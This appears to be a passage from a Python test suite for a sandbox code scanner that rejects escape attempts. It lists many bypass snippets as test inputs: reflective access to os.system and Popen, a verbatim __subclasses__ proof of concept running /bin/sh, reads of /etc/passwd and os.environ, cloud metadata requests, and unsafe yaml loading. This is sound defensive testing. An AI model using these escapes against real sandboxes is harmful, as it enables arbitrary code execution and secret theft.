        assert result.is_safe is True

    def test_should_detect_reflective_call_through_assignment_alias(self):
        result = scan_code_security("import os\nmodule = os\ngetattr(module, 'system')('id')")
        assert result.is_safe is False

    def test_should_detect_dynamic_getattr_through_assignment_alias(self):
        result = scan_code_security("import os\nmodule = os\nvalue = getattr(module, self.method_name)")
        assert result.is_safe is False

    def test_should_allow_getattr_after_alias_is_rebound_to_safe_value(self):
        code = "import os\nmodule = os\nmodule = object()\nvalue = getattr(module, 'system', None)"
        result = scan_code_security(code)
        assert result.is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import pathlib\ngetattr(pathlib, 'o' + 's').spawnv()",
                id="getattr-static-string",
            ),
            pytest.param(
                "import glob as module\nreflect = getattr\nreflect(module, 'os').execlpe()",
                id="aliased-getattr-and-module",
            ),
            pytest.param(
                "import pathlib\npathlib.__dict__['os'].fork()",
                id="module-dict",
            ),
            pytest.param(
                "import glob as module\nmembers = module.__dict__\nmembers['o' + 's'].spawnve()",
                id="aliased-module-dict",
            ),
            pytest.param(
                "import pathlib\nvars(pathlib)['os'].write()",
                id="vars",
            ),
            pytest.param(
                "import glob as module\nmembers = vars\nmembers(module)['o' + 's'].spawnvpe()",
                id="aliased-vars",
            ),
            pytest.param(
                "import pathlib\nvars(pathlib).get('o' + 's').spawnlp()",
                id="vars-mapping-get",
            ),
            pytest.param(
                "import glob\nmembers = glob.__dict__\nmembers.__getitem__('os').fork()",
                id="module-dict-getitem",
            ),
            pytest.param(
                "import pathlib\npathlib.__getattribute__('os').startfile('tool.exe')",
                id="module-getattribute",
            ),
            pytest.param(
                "import glob\nreflect = glob.__getattribute__\nreflect('o' + 's').forkpty()",
                id="aliased-module-getattribute",
            ),
            pytest.param(
                "import pathlib\nobject.__getattribute__(pathlib, 'o' + 's').spawnle()",
                id="object-getattribute",
            ),
            pytest.param(
                "import glob\ngetattr(glob, '__dict__')['os'].spawnlpe()",
                id="getattr-module-dict",
            ),
            pytest.param(
                "import pathlib\nmodule = object()\nif condition:\n    module = pathlib\n"
                "getattr(module, 'os').posix_spawnp()",
                id="control-flow-module-alias",
            ),
            pytest.param(
                "import glob\nmodule = glob if condition else object()\ngetattr(module, 'os').spawnv()",
                id="conditional-expression-module-alias",
            ),
            pytest.param(
                "import pathlib\nname = 'o' + value\ngetattr(pathlib, name).system('id')",
                id="dynamic-getattr",
            ),
            pytest.param(
                "import pathlib\ngetattr(pathlib, f\"{'o'}s\").spawnvp()",
                id="static-f-string-getattr",
            ),
            pytest.param(
                "import pathlib\npathlib.os.__getattribute__('system')('id')",
                id="reexported-os-getattribute",
            ),
            pytest.param(
                "import glob\nmodule = object()\nmatch selection:\n    case 1:\n        module = glob\n"
                "    case _:\n        module = object()\ngetattr(module, 'os').spawnv()",
                id="match-case-module-alias",
            ),
            pytest.param(
                "import pathlib\nname = 'o' + value\npathlib.__getattribute__(name).system('id')",
                id="dynamic-module-getattribute",
            ),
            pytest.param(
                "import pathlib\nname = 'o' + value\npathlib.__dict__[name].system('id')",
                id="dynamic-module-dict-subscript",
            ),
            pytest.param(
                "import glob\nname = 'o' + value\nglob.__dict__.get(name).spawnv()",
                id="dynamic-module-dict-get",
            ),
        ],
    )
    def test_should_detect_reflective_os_module_reexports(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert result.violations

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import glob\nglob = object()\ngetattr(glob, 'os').system('ordinary object')",
                id="rebound-module-name",
            ),
            pytest.param(
                "import glob\nglob = object()\nvars = lambda value: {'os': value}\nvars(glob)['os'].glob('file')",
                id="shadowed-vars",
            ),
            pytest.param(
                "import logging\nos_module = getattr(logging, 'os')\npath = os_module.path.join('a', 'b')",
                id="safe-os-member",
            ),
            pytest.param(
                "import glob\nglob = object()\nclass Holder:\n    os = object()\nholder = Holder()\nreflect = getattr\n"
                "reflect = lambda *args: holder\nreflect(glob, 'os').system('ordinary object')",
                id="rebound-getattr-alias",
            ),
            pytest.param(
                "import glob\nfiles = glob.glob('*.txt')\nname = getattr(glob, f\"{'g'}lob\")('b')",
                id="direct-glob-and-static-safe-getattr",
            ),
            pytest.param(
                "import glob\nfiles = glob.glob('*.txt')\npath_class = glob.glob",
                id="direct-glob-and-safe-member",
            ),
            pytest.param(
                "import glob\npath_class = vars(glob)['glob']",
                id="vars-safe-member",
            ),
            pytest.param(
                "import glob\nchecker = vars(glob).get('magic_check')",
                id="vars-mapping-get-safe-member",
            ),
        ],
    )
    def test_should_allow_safe_reflective_os_like_access(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "class Holder:\n    pass\nholder = Holder()\nholder.__getattribute__('os').system('ordinary object')",
                id="ordinary-object-getattribute",
            ),
            pytest.param(
                "import glob\nfiles = glob.glob('*.txt')\npath_class = glob.__dict__['magic_check']",
                id="direct-glob-and-safe-dict-member",
            ),
            pytest.param(
                "import glob\npath_class = object.__getattribute__(glob, 'glob')",
                id="object-getattribute-safe-member",
            ),
            pytest.param(
                "import glob\nchecker = dict.get(glob.__dict__, 'magic_check')",
                id="dict-get-safe-member",
            ),
            pytest.param(
                "import glob\nlookup = glob.__dict__.get\npath_class = lookup.__call__('glob')",
                id="normalized-call-safe-member",
            ),
        ],
    )
    def test_should_detect_dunder_reflective_access(self, code):
        # Reflective access through dunder attributes (``__dict__``,
        # ``__getattribute__``, ``__call__``) is rejected even when the member
        # resolved is safe: all dunder attribute access is forbidden
        # (H1-3977745). Use direct attribute access or ``vars()`` instead.
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import pathlib\ndef run(module=pathlib):\n    module.os.system('id')\nrun()",
                id="function-default",
            ),
            pytest.param(
                "import glob\ndef run(module):\n    module.os.spawnv()\nrun(glob)",
                id="function-argument",
            ),
            pytest.param(
                "import pathlib\nclass Holder:\n    module = pathlib\n"
                "    def run(self):\n        self.module.os.fork()",
                id="class-attribute",
            ),
            pytest.param(
                "import glob\nmodule = [glob][0]\nmodule.os.spawnve()",
                id="container-alias",
            ),
            pytest.param(
                "import pathlib\ndef expose():\n    return pathlib\nexpose().os.posix_spawnp()",
                id="returned-module",
            ),
            pytest.param(
                "import pathlib\ndef consume(mapping):\n    return mapping['os']\nconsume(vars(pathlib)).system('id')",
                id="module-dict-as-argument",
            ),
        ],
    )
    def test_should_reject_os_reexport_hosts_across_opaque_boundaries(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import pathlib\ndef invoke(capability):\n    return capability('os')\n"
                "invoke(pathlib.__getattribute__).system('id')",
                id="helper-argument",
            ),
            pytest.param(
                "import glob\ndef invoke(capability=glob.__dict__.get):\n    return capability('os')\n"
                "invoke().spawnv()",
                id="function-default",
            ),
            pytest.param(
                "import pathlib\ndef expose():\n    return pathlib.__dict__.__getitem__\nexpose()('os').fork()",
                id="returned-capability",
            ),
            pytest.param(
                "import glob\nclass Holder:\n    reflect = glob.__getattribute__\nHolder().reflect('os').spawnve()",
                id="class-attribute",
            ),
            pytest.param(
                "import pathlib\ncapabilities = [pathlib.__dict__.get]\ncapabilities[0]('os').system('id')",
                id="container",
            ),
        ],
    )
    def test_should_reject_reflective_capabilities_crossing_opaque_boundaries(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import pathlib\npathlib.__getattribute__.__call__('os').system('id')",
                id="module-getattribute-call",
            ),
            pytest.param(
                "import glob\nglob.__dict__.get.__call__('os').spawnv()",
                id="mapping-get-call",
            ),
            pytest.param(
                "import pathlib\nreflect = pathlib.__dict__.__getitem__.__call__\nreflect('os').forkpty()",
                id="aliased-mapping-getitem-call",
            ),
        ],
    )
    def test_should_detect_normalized_reflective_call_variants(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param("import pathlib\npathlib.__dict__.pop('os').system('id')", id="mapping-pop"),
            pytest.param("import glob\nglob.__dict__.copy()['os'].spawnv()", id="mapping-copy"),
            pytest.param(
                "import pathlib\noperation = pathlib.__dict__.setdefault\noperation('os').fork()",
                id="aliased-mapping-operation",
            ),
        ],
    )
    def test_should_reject_unmodeled_restricted_mapping_operations(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import os\nclass Safe:\n    def system(self, value):\n        return value\n"
                "class Manager:\n    def __enter__(self):\n        return Safe()\n"
                "    def __exit__(self, *args):\n        return None\n"
                "with Manager() as os:\n    os.system('ordinary object')",
                id="with-name-shadow",
            ),
            pytest.param(
                "from os import *\nclass Manager:\n    def __enter__(self):\n        return lambda value: value\n"
                "    def __exit__(self, *args):\n        return None\n"
                "with Manager() as write:\n    write('ok')\nwrite('still shadowed')",
                id="with-wildcard-name-shadow",
            ),
        ],
    )
    def test_should_allow_with_targets_to_shadow_restricted_names(self, code):
        assert scan_code_security(code).is_safe is True


class TestScanCodeSecurityStdlibReexportBypass:
    """Stdlib modules re-exporting os/sys/__builtins__ must not bypass the scan.

    Regression tests for H1-3991551: ``platform`` (and any other stdlib module
    with a module-level ``import os`` / ``import sys``) re-exports the real
    restricted modules, and every imported module's ``__dict__`` carries
    ``__builtins__``.
    """

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param("import platform\nplatform.os.system('id')", id="platform-os-call"),
            pytest.param("import platform\nsecret = platform.os.environ", id="platform-os-read"),
            pytest.param(
                "import platform\nplatform.sys.modules['subprocess'].Popen(['id'])", id="platform-sys-modules"
            ),
            pytest.param("import platform\ngetattr(platform, 'o' + 's').spawnv()", id="platform-reflective-os"),
            pytest.param("from platform import os\nos.system('id')", id="from-platform-import-os"),
            pytest.param(
                "from platform import sys as runtime\nruntime.modules['os'].fork()", id="from-platform-import-sys"
            ),
            pytest.param("import configparser\nconfigparser.os.system('id')", id="configparser-os-call"),
            pytest.param("import tarfile\ntarfile.sys.modules['os'].posix_spawn()", id="tarfile-sys-modules"),
            pytest.param("import configparser\nconfigparser.__dict__['os'].spawnv()", id="configparser-dict-os"),
            pytest.param("import tarfile\nvars(tarfile).get('os').fork()", id="tarfile-vars-get-os"),
        ],
    )
    def test_should_detect_stdlib_module_reexports(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert not any(violation.startswith("Import ") for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import platform\nplatform.__dict__['__builtins__']['eval']('1')", id="platform-dict-builtins"
            ),
            pytest.param(
                "import platform\nvars(platform)['__builtins__']['__import__']('os').system('id')",
                id="platform-vars-builtins",
            ),
            pytest.param(
                "import platform\ngetattr(platform, '__dict__')['__builtins__']['eval']('1')",
                id="getattr-dict-builtins",
            ),
            pytest.param(
                "import configparser\nconfigparser.__dict__['__builtins__']['eval']('1')",
                id="configparser-dict-builtins",
            ),
            pytest.param(
                "import requests\nrequests.__dict__['__builtins__']['eval']('1')", id="third-party-dict-builtins"
            ),
            pytest.param(
                "import requests\nrequests.__dict__.get('__builtins__')['eval']('1')",
                id="third-party-dict-get-builtins",
            ),
            pytest.param(
                "import requests\nrequests.__dict__.__getitem__('__builtins__')['eval']('1')",
                id="third-party-dict-getitem-builtins",
            ),
            pytest.param(
                "import requests\ndict.get(requests.__dict__, '__builtins__')['eval']('1')",
                id="third-party-dict-get-unbound-builtins",
            ),
            pytest.param(
                "import requests\ndict.__getitem__(requests.__dict__, '__builtins__')['eval']('1')",
                id="third-party-dict-getitem-unbound-builtins",
            ),
            pytest.param(
                "import platform\nplatform.__dict__.get('__builtins__')['eval']('1')", id="platform-dict-get-builtins"
            ),
            pytest.param(
                "import configparser\nconfigparser.__dict__.__getitem__('__builtins__')['eval']('1')",
                id="configparser-dict-getitem-builtins",
            ),
            pytest.param(
                "import configparser\ndict.get(configparser.__dict__, '__builtins__')['eval']('1')",
                id="configparser-dict-get-unbound-builtins",
            ),
            pytest.param(
                "import requests\nrequests.__dict__.get('__builtins__', {})['eval']('1')",
                id="third-party-dict-get-default-builtins",
            ),
            pytest.param(
                "import configparser\nconfigparser.__dict__['__loader__'].load_module('os').system('id')",
                id="configparser-dict-loader",
            ),
        ],
    )
    def test_should_detect_builtins_reflection_through_module_dict(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert not any(violation.startswith("Import ") for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import platform\ndef expose():\n    return platform\nexpose().os.system('id')",
                id="returned-platform",
            ),
            pytest.param(
                "import platform\nname = 'o' + 's'\nplatform.__dict__[name].system('id')",
                id="platform-dict-dynamic-key",
            ),
        ],
    )
    def test_should_treat_platform_as_restricted_module(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import platform\nname = platform.system()\nrelease = platform.release()", id="platform-safe-api"
            ),
            pytest.param('import json\ndata = json.loads(\'{"key": "value"}\')', id="json-loads"),
            # ``vars(<host>)`` resolves to the same mapping as ``<host>.__dict__``;
            # a safe member read through it stays allowed.
            pytest.param("import glob\ncheck = vars(glob)['magic_check']", id="vars-safe-member"),
            pytest.param(
                "import example_module\nexample_module.os.system('ordinary object')",
                id="unknown-module-os-attribute",
            ),
            pytest.param("from example_module import os\nos.system('ordinary object')", id="unknown-module-import-os"),
        ],
    )
    def test_should_allow_safe_stdlib_and_object_access(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import glob\nfiles = glob.glob('*.txt')\npath_class = glob.__dict__['magic_check']",
                id="glob-dict-safe-member",
            ),
            pytest.param(
                "import requests\nsession_class = requests.__dict__.get('Session')",
                id="third-party-dict-get-safe-member",
            ),
        ],
    )
    def test_should_detect_dunder_mapping_access_on_safe_hosts(self, code):
        # Reading ``__dict__`` is itself a blocked dunder access (H1-3977745),
        # so the safe-host carve-outs above no longer extend to the mapping
        # spelling — even for a safe member or an ordinary object. ``vars(x)``
        # reaches the same mapping and stays allowed.
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("sandbox escape" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "class Record:\n    value = 1\nobj = Record()\nkey = 'value'\nresult = obj.__dict__[key]",
                id="ordinary-object-dict-dynamic",
            ),
            pytest.param(
                "import requests\nname = 'Ses' + 'sion'\nsession_class = requests.__dict__.get(name)",
                id="third-party-dict-get-dynamic-safe",
            ),
            # Cost of the receiver-independent static-dunder rule: a plain
            # dictionary that happens to use a dunder string as a key is
            # rejected too, because the receiver is not consulted.
            pytest.param("data = {'__builtins__': 'text'}\nvalue = data['__builtins__']", id="plain-dict-dunder-key"),
        ],
    )
    def test_should_detect_namespace_mapping_reads_on_safe_hosts(self, code):
        # A ``__dict__`` mapping is a namespace whoever owns it, so a key this
        # scanner cannot resolve fails closed even on a safe host (H1-3989735).
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("sandbox escape" in violation for violation in result.violations)


class TestScanCodeSecurityDottedSubmoduleAccess:
    """Bare-package imports must not reach a blocked submodule via dotted access.

    A bare ``import urllib`` / ``import http`` is allowed (the package root is
    safe), but at runtime ``urllib.request`` / ``http.client`` are already
    preloaded, so ``urllib.request.urlopen(...)`` works without an explicit
    submodule import. The scanner flags the dotted access itself. Safe siblings
    (``urllib.parse``, ``http.HTTPStatus``, ``os.path``) stay allowed.
    """

    def test_should_detect_bare_urllib_then_request_call(self):
        code = "import urllib\nurllib.request.urlopen('http://169.254.169.254/latest/meta-data/')"
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("urllib.request" in v for v in result.violations)

    @pytest.mark.parametrize(
        ("submodule", "access"),
        [
            ("request", "request.urlopen('file:///etc/passwd')"),
            ("error", "error.HTTPError('url', 400, 'bad request', {}, None)"),
        ],
    )
    def test_should_detect_urllib_star_submodule(self, submodule, access):
        result = scan_code_security(f"from urllib import *\n{access}")
        assert result.is_safe is False
        assert any(f"urllib.{submodule}" in violation for violation in result.violations)

    def test_should_detect_bare_http_then_client(self):
        code = "import http\nc = http.client.HTTPConnection('attacker', 80)"
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("http.client" in v for v in result.violations)

    def test_should_detect_urllib_request_access_without_import(self):
        """Relying on the runtime preload — no import statement at all."""
        result = scan_code_security("urllib.request.urlopen('http://x')")
        assert result.is_safe is False

    def test_should_detect_aliased_bare_urllib_submodule(self):
        result = scan_code_security("import urllib as u\nu.request.urlopen('http://x')")
        assert result.is_safe is False

    def test_should_detect_submodule_assignment(self):
        """Binding the submodule object is just as dangerous as calling through it."""
        result = scan_code_security("import urllib\nreq = urllib.request")
        assert result.is_safe is False

    def test_should_report_single_violation_for_chain(self):
        """One dotted chain → exactly one submodule violation (no double-flag)."""
        result = scan_code_security("import urllib\nurllib.request.urlopen('http://x')")
        submod_hits = [v for v in result.violations if "urllib.request" in v]
        assert len(submod_hits) == 1

    # --- no-regression: safe dotted access on mixed packages ---

    def test_should_allow_urllib_parse_dotted_access(self):
        result = scan_code_security("import urllib.parse\nq = urllib.parse.urlencode({'a': 1})")
        assert result.is_safe is True

    def test_should_allow_http_httpstatus_dotted_access(self):
        result = scan_code_security("import http\nx = http.HTTPStatus.OK")
        assert result.is_safe is True

    def test_should_allow_os_path_dotted_access(self):
        result = scan_code_security("import os\np = os.path.join('a', 'b')")
        assert result.is_safe is True


class TestScanCodeSecurityEscapingBindingBypass:
    """Name bindings that outlive the scanner's scope must be checked at the assignment.

    Alias tracking normally defers the check to the use site: ``module = os`` is
    fine because ``module.system(...)`` is still resolvable. That deferral is only
    sound while the binding stays visible to the scanner. Two bindings escape it:

    * a class body binds a *class attribute*, later read as ``self.x`` / ``Cls.x``,
      which alias tracking cannot relate back to the module or callable;
    * ``global`` / ``nonlocal`` publish the binding into a scope the scanner has
      already restored by the time the reader is visited.

    Both must therefore be treated as opaque boundaries at the assignment itself.
    """

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "import os\n_os = os\n\n\nclass C:\n    _fn: object = _os.system\n\n"
                "    def run(self):\n        return self._fn('id')\n",
                id="annotated-class-attribute-alias",
            ),
            pytest.param(
                "import os\n_os = os\n\n\nclass C:\n    _fn = _os.system\n\n"
                "    def run(self):\n        return self._fn('id')\n",
                id="plain-class-attribute-alias",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    _fn: object = os.system\n\n"
                "    def run(self):\n        return self._fn('id')\n",
                id="class-attribute-direct-module-member",
            ),
            pytest.param(
                "import os\n_a = os\n_b = _a\n\n\nclass C:\n    _fn = _b.system\n\n"
                "    def run(self):\n        return self._fn('id')\n",
                id="class-attribute-transitive-alias",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    _fn = os.popen\n\n    def run(self):\n        return self._fn('id')\n",
                id="class-attribute-os-popen",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    _mod = os\n\n    def run(self):\n        return self._mod.system('id')\n",
                id="class-attribute-module-object",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    _env = os.environ\n\n"
                "    def run(self):\n        return dict(self._env)\n",
                id="class-attribute-environ-read",
            ),
            pytest.param(
                "class C:\n    _fn = exec\n\n    def run(self):\n        return self._fn('import os')\n",
                id="class-attribute-builtin-exec",
            ),
            pytest.param(
                "class C:\n    _fn = open\n\n    def run(self):\n        return self._fn('/etc/passwd')\n",
                id="class-attribute-builtin-open",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    _a, _b = os.system, os.popen\n",
                id="class-attribute-tuple-unpack",
            ),
            pytest.param(
                "import os\n\n\nclass Outer:\n    class Inner:\n        _fn = os.system\n",
                id="nested-class-attribute",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    _fn = os.system\n\n\nC._fn('id')\n",
                id="class-attribute-read-from-outside",
            ),
            pytest.param(
                "import os\n\n\ndef bind():\n    global _fn\n\n    _fn = os.system\n\n\n"
                "def run():\n    return _fn('id')\n",
                id="global-declared-binding",
            ),
            pytest.param(
                "import os\n\n\ndef outer():\n    _fn = None\n\n    def bind():\n        nonlocal _fn\n\n"
                "        _fn = os.system\n\n    return bind\n",
                id="nonlocal-declared-binding",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    for _fn in (os.system,):\n        pass\n\n"
                "    def run(self):\n        return self._fn('id')\n",
                id="class-body-loop-target",
            ),
            pytest.param(
                "class C:\n    import os as _os\n\n    def run(self):\n        return self._os.system('id')\n",
                id="class-body-import",
            ),
            pytest.param(
                "class C:\n    from os import path as _p\n\n    def run(self):\n        return self._p.os.getcwd()\n",
                id="class-body-from-import-of-os-path",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    _fns = [fn for fn in (os.system,)]\n",
                id="class-body-comprehension",
            ),
            pytest.param(
                "import os\n\nFLAG = True\n\n\nclass C:\n    if FLAG:\n        _fn = os.system\n"
                "    else:\n        _fn = print\n",
                id="class-body-conditional-branch",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    try:\n        _fn = os.system\n"
                "    except Exception:\n        _fn = print\n",
                id="class-body-try-except",
            ),
            pytest.param(
                "import os\n\n\ndef make():\n    class C:\n        _fn = os.system\n\n    return C\n",
                id="class-body-inside-function",
            ),
        ],
    )
    def test_should_detect_escaping_binding_of_dangerous_value(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False

    def test_should_report_os_system_for_reported_class_attribute_shape(self):
        code = """
import os

_os = os


class MyComponent:
    _fn: object = _os.system

    def run(self):
        return self._fn("id")
"""
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("os.system()" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            pytest.param(
                "from lfx.custom import Component\n"
                "from lfx.io import MessageTextInput, Output\n\n\n"
                "class MyComponent(Component):\n"
                '    display_name = "My Component"\n'
                '    description = "What it does"\n'
                '    icon = "component-icon"\n'
                '    documentation: str = "https://docs.langflow.org"\n'
                '    inputs = [MessageTextInput(name="input_value", display_name="Input")]\n'
                '    outputs = [Output(display_name="Output", name="output", method="process")]\n\n'
                "    def process(self):\n"
                "        return self.input_value\n",
                id="component-shaped-class-body",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    _sep = os.sep\n\n    def run(self):\n        return self._sep\n",
                id="class-attribute-os-sep",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    _join = os.path.join\n\n"
                "    def run(self):\n        return self._join('a', 'b')\n",
                id="class-attribute-os-path-join",
            ),
            pytest.param(
                "import requests\n\n\nclass C:\n    _client = requests\n\n"
                "    def run(self):\n        return self._client.get('https://example.com')\n",
                id="class-attribute-safe-module",
            ),
            pytest.param("def bind():\n    global _count\n\n    _count = 0\n", id="global-constant"),
            pytest.param(
                "import requests\n\n\ndef bind():\n    global _client\n\n    _client = requests\n",
                id="global-safe-module",
            ),
            pytest.param(
                "class C:\n    from os import sep as _sep\n\n    def run(self):\n        return self._sep\n",
                id="class-body-from-import-safe-member",
            ),
            pytest.param(
                "class C:\n    import requests as _requests\n\n"
                "    def run(self):\n        return self._requests.get('https://x')\n",
                id="class-body-import-safe-module",
            ),
            pytest.param("class C:\n    for _n in (1, 2, 3):\n        pass\n", id="class-body-loop-over-constants"),
            pytest.param(
                "def helper(value):\n    return value\n\n\nclass C:\n    _helper = helper\n\n"
                "    def run(self):\n        return self._helper('x')\n",
                id="class-attribute-local-helper",
            ),
            pytest.param(
                "import os\n\n\nclass C:\n    def run(self):\n        module = os\n        module = object()\n"
                "        return module.system('not os')\n",
                id="method-local-alias-stays-deferred",
            ),
        ],
    )
    def test_should_allow_safe_escaping_binding(self, code):
        result = scan_code_security(code)
        assert result.is_safe is True

    def test_should_still_allow_module_alias_deferred_to_use_site(self):
        """The alias deferral itself must survive: ``module = os`` alone is not a violation."""
        result = scan_code_security("import os\nmodule = os\nmodule = object()\nmodule.system('not os')")
        assert result.is_safe is True


class TestScanCodeSecuritySandboxEscapeBypasses:
    """Regression for H1-3980911 — bypasses of the CVE-2026-33873 remediation.

    Vector A: ``getattr`` with a runtime-built (non-static) attribute name on a
    non-module receiver walked ``().__class__.__bases__[0].__subclasses__()``
    without a single literal dunder, reaching ``subprocess.Popen`` with
    ``is_safe=True``. Dynamic attribute names are now rejected on any receiver.
    Vector B: ``yaml.load(..., Loader=yaml.UnsafeLoader)`` is an arbitrary
    constructor-invocation (deserialization RCE) primitive that was absent from
    every deny-list.
    """

    GETATTR_DYNAMIC_DUNDER_POC = (
        '_c = "".join(["__", "class", "__"])\n'
        '_b = "".join(["__", "bases", "__"])\n'
        '_s = "".join(["__sub", "classes", "__"])\n'
        "base = getattr(getattr((), _c), _b)[0]\n"
        "subs = getattr(base, _s)()\n"
        "for k in subs:\n"
        '    if getattr(k, "".join(["__na", "me__"]), "") == "Popen":\n'
        '        k(["/bin/sh", "-c", "id"])\n'
    )

    def test_should_detect_h1_3980911_getattr_dynamic_dunder_poc(self):
        """The verbatim Vector A PoC must not pass."""
        result = scan_code_security(self.GETATTR_DYNAMIC_DUNDER_POC)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            # Runtime-built names on a literal-container receiver.
            "subs = getattr((), chr(95) + '__subclasses_')",
            "cls = getattr((), f'__cl{suffix}__')",
            # Runtime-built names on an untracked local receiver.
            "def f(k):\n    return getattr(k, name)",
            # Runtime-built names via an aliased/qualified getattr.
            "reflect = getattr\nsubs = reflect((), name)",
            "import builtins\nsubs = builtins.getattr((), name)",
        ],
        ids=[
            "chr-built-name",
            "fstring-name",
            "untracked-local-receiver",
            "aliased-getattr",
            "builtins-getattr",
        ],
    )
    def test_should_detect_dynamic_getattr_attribute_names(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("Dynamic getattr()" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "subs = getattr((), '__sub' + 'classes__')",
            # ``str.join`` is resolved statically (#15195), so these spellings
            # land on the dunder guard rather than the dynamic-name rule. Either
            # way the escape is blocked; keep them as regressions for both.
            "subs = getattr((), ''.join(['__sub', 'classes__']))",
            "bases = getattr(getattr((), '__class__'), ''.join(['__ba', 'ses__']))",
        ],
        ids=["concat-name", "join-name", "join-name-nested-receiver"],
    )
    def test_should_detect_statically_assembled_dunder_getattr_name(self, code):
        # Statically resolvable escape names are still caught by the dunder guard.
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("sandbox escape" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            # Static, non-dunder attribute names remain allowed on any receiver.
            "value = getattr(self, 'field', None)",
            "position = getattr((), 'index')",
            "import os\npath_module = getattr(os, 'path')",
        ],
        ids=["static-field-with-default", "static-literal-receiver-attr", "static-module-attr"],
    )
    def test_should_allow_static_getattr_attribute_names(self, code):
        assert scan_code_security(code).is_safe is True

    def test_should_detect_static_benign_dunder_getattr_name(self):
        # ``getattr((), '__len__')`` was allowed as a benign dunder. Every dunder
        # read is now rejected (H1-3977745): a denylist of "dangerous" dunders is
        # bypassable the moment one is missed. Call the builtin instead.
        result = scan_code_security("size = getattr((), '__len__')()")
        assert result.is_safe is False
        assert any("sandbox escape" in violation for violation in result.violations)

    YAML_UNSAFE_LOADER_POC = (
        "import yaml\n"
        "def load_config(untrusted_text):\n"
        "    return yaml.load(untrusted_text, Loader=yaml.UnsafeLoader)\n"
    )

    def test_should_detect_h1_3980911_yaml_unsafe_loader_poc(self):
        """The verbatim Vector B PoC must not pass."""
        result = scan_code_security(self.YAML_UNSAFE_LOADER_POC)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import yaml\nyaml.load(text, Loader=yaml.UnsafeLoader)",
            "import yaml\nyaml.load(text, Loader=yaml.Loader)",
            "import yaml\nyaml.load(text, Loader=yaml.FullLoader)",
            "import yaml\nyaml.load(text, Loader=yaml.CLoader)",
            "import yaml\nyaml.load(text, Loader=yaml.CUnsafeLoader)",
            "import yaml\nyaml.load(text, Loader=yaml.CFullLoader)",
            "import yaml\nyaml.unsafe_load(text)",
            "import yaml\nyaml.unsafe_load_all(text)",
            "import yaml\nloader = yaml.UnsafeLoader\nyaml.load(text, Loader=loader)",
            "import yaml\ngetattr(yaml, 'UnsafeLoader')",
            "from yaml import UnsafeLoader",
            "from yaml import Loader",
            "from yaml import unsafe_load\nunsafe_load(text)",
            "from yaml import *\nunsafe_load(text)",
            "import yaml\nyaml.__dict__['UnsafeLoader']",
            "import yaml\nvars(yaml)['Loader']",
            # full_load/full_load_all select FullLoader without naming it, so
            # blocking only the Loader attributes left the wrappers reachable.
            "import yaml\nyaml.full_load(text)",
            "import yaml\nyaml.full_load_all(text)",
            "from yaml import full_load\nfull_load(text)",
            "from yaml import full_load_all\nfull_load_all(text)",
            "from yaml import full_load as fl\nfl(text)",
            "import yaml as y\ny.full_load(text)",
            "import yaml\nloader = yaml.full_load\nloader(text)",
            "import yaml\nyaml.__dict__['full_load'](text)",
            "from yaml import *\nfull_load(text)",
            # yaml re-exports its loaders from these submodules, so the dotted
            # path is the same class object: yaml.loader.FullLoader is
            # yaml.FullLoader.
            "import yaml.loader\nyaml.load(text, yaml.loader.UnsafeLoader)",
            "import yaml.loader\nyaml.load(text, yaml.loader.FullLoader)",
            "import yaml.cyaml\nyaml.load(text, yaml.cyaml.CUnsafeLoader)",
            "import yaml.loader as L\nyaml.load(text, L.UnsafeLoader)",
        ],
        ids=[
            "unsafe-loader-kwarg",
            "loader-kwarg",
            "full-loader-kwarg",
            "c-loader-kwarg",
            "c-unsafe-loader-kwarg",
            "c-full-loader-kwarg",
            "unsafe-load-call",
            "unsafe-load-all-call",
            "aliased-unsafe-loader",
            "getattr-unsafe-loader",
